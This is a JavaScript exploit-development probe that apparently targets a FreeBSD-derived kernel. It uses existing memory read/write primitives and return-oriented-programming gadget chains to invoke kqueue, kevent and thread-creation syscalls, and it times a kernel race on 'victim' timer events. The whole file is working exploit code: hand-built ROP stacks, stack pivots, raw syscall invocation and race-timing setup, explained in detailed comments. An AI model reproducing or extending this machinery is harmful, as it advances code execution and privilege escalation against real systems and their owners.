// probe141 — measure the victims' task-completion delay directly (safe).
//
// probe138 (future-deadline burst + 8 ticklers + anchored wake + sweep) did
// not fire, but we still do not know whether the victims' tasks were delayed
// at all: the delete could have been too early/late, or the queue was empty.
//
// This probe runs the same setup up to the wake and then *blocks* on the
// victims' kqueue, timestamping when their first three tasks complete:
//
//   decoys ts=+10 ms (no ticklers) -> 8 GET ticklers -> victims ts=+8.5 ms
//   tA (right after victim arm) -> sleep 8.6 ms -> tB
//   blocking GET(K, nevents=1, timeout=100 ms) -> tC1  (1st victim task runs)
//   blocking GET -> tC2, blocking GET -> tC3
//
// Reading:
//   tC1 - tA - 8.5 ms = delay from the victim deadline to its task running.
//       ~0            -> no backlog; the timer/worker kept up with the burst.
//       ms-scale      -> backlog exists; probe138's delete timing was wrong.
//   tC2 - tC1, tC3 - tC2 = per-task drain spacing (w) under the tickler load.
//   get counts 0 at tC* means the blocking GET timed out (task never ran).
const P141_NDEC = 768;
const P141_NVIC = 6;
const P141_NTICK = 8;
const P141_DEC_US = 10000;
const P141_VIC_US = 8500;
const P141_SLEEP_US = 8600;
const P141_DEC_ID0 = 0x1000;
const P141_VIC_ID0 = 0x3000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const GETTIMEOFDAY = S(0x1d930);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac = (us) => (BigInt(us) * US) / 1000000n;

  const tsDec = m(16);
  write64(tsDec + 0, 0);
  write64(tsDec + 8, frac(P141_DEC_US));
  const tsVic = m(16);
  write64(tsVic + 0, 0);
  write64(tsVic + 8, frac(P141_VIC_US));
  const tsSleep = m(16);
  write64(tsSleep + 0, 0);
  write64(tsSleep + 8, BigInt(P141_SLEEP_US) * 1000n);
  const tsBlock = m(16);
  write64(tsBlock + 0, 0);
  write64(tsBlock + 8, 100000000n); // 100 ms blocking timeout

  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  const decCh = m(P141_NDEC * 0x20);
  for (let i = 0; i < P141_NDEC; i++) chAt(decCh, i, P141_DEC_ID0 + i, -15, 0x1 | 0x10, 0, tsDec, 0);
  const vicCh = m(P141_NVIC * 0x20);
  for (let i = 0; i < P141_NVIC; i++) chAt(vicCh, i, P141_VIC_ID0 + i, -15, 0x1 | 0x10, 0, tsVic, 0);

  const tvA = m(16);
  const tvB = m(16);
  const tvC1 = m(16);
  const tvC2 = m(16);
  const tvC3 = m(16);
  const ev1 = m(0x20);
  const ev2 = m(0x20);
  const ev3 = m(0x20);

  const threads = [];
  for (let k = 0; k < P141_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0);
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqd' });
  const kSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P141_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });

  for (let k = 0; k < P141_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });

  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK' });
  const vicSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, vicCh, t.pop_rdx, P141_NVIC, t.pop_rcx, 0, KEVENT, t.pop_rdi, vicSlot, t.store_rax],
    tag: 'vic',
  });

  calls.push({ raw: [t.pop_rdi, tvA, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvA' });
  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep',
  });
  calls.push({ raw: [t.pop_rdi, tvB, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvB' });

  for (let k = 0; k < 3; k++) {
    const tv = [tvC1, tvC2, tvC3][k];
    const ev = [ev1, ev2, ev3][k];
    calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rG' + k });
    const gs = nextSlot();
    calls.push({
      raw: [
        t.pop_rsi, 0,
        t.pop_rdx, 0,
        t.pop_rcx, ev,
        t.pop_r8, 1,
        t.pop_r9, tsBlock,
        KEVENT,
        t.pop_rdi, gs, t.store_rax,
      ],
      tag: 'g' + k,
    });
    calls.push({ raw: [t.pop_rdi, tv, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvC' + (k + 1) });
  }

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'tvA', addr: tvA, length: 16 },
    { tag: 'tvB', addr: tvB, length: 16 },
    { tag: 'tvC1', addr: tvC1, length: 16 },
    { tag: 'tvC2', addr: tvC2, length: 16 },
    { tag: 'tvC3', addr: tvC3, length: 16 },
    { tag: 'ev1', addr: ev1, length: 32 },
    { tag: 'ev2', addr: ev2, length: 32 },
    { tag: 'ev3', addr: ev3, length: 32 },
  ];
  return calls;
}
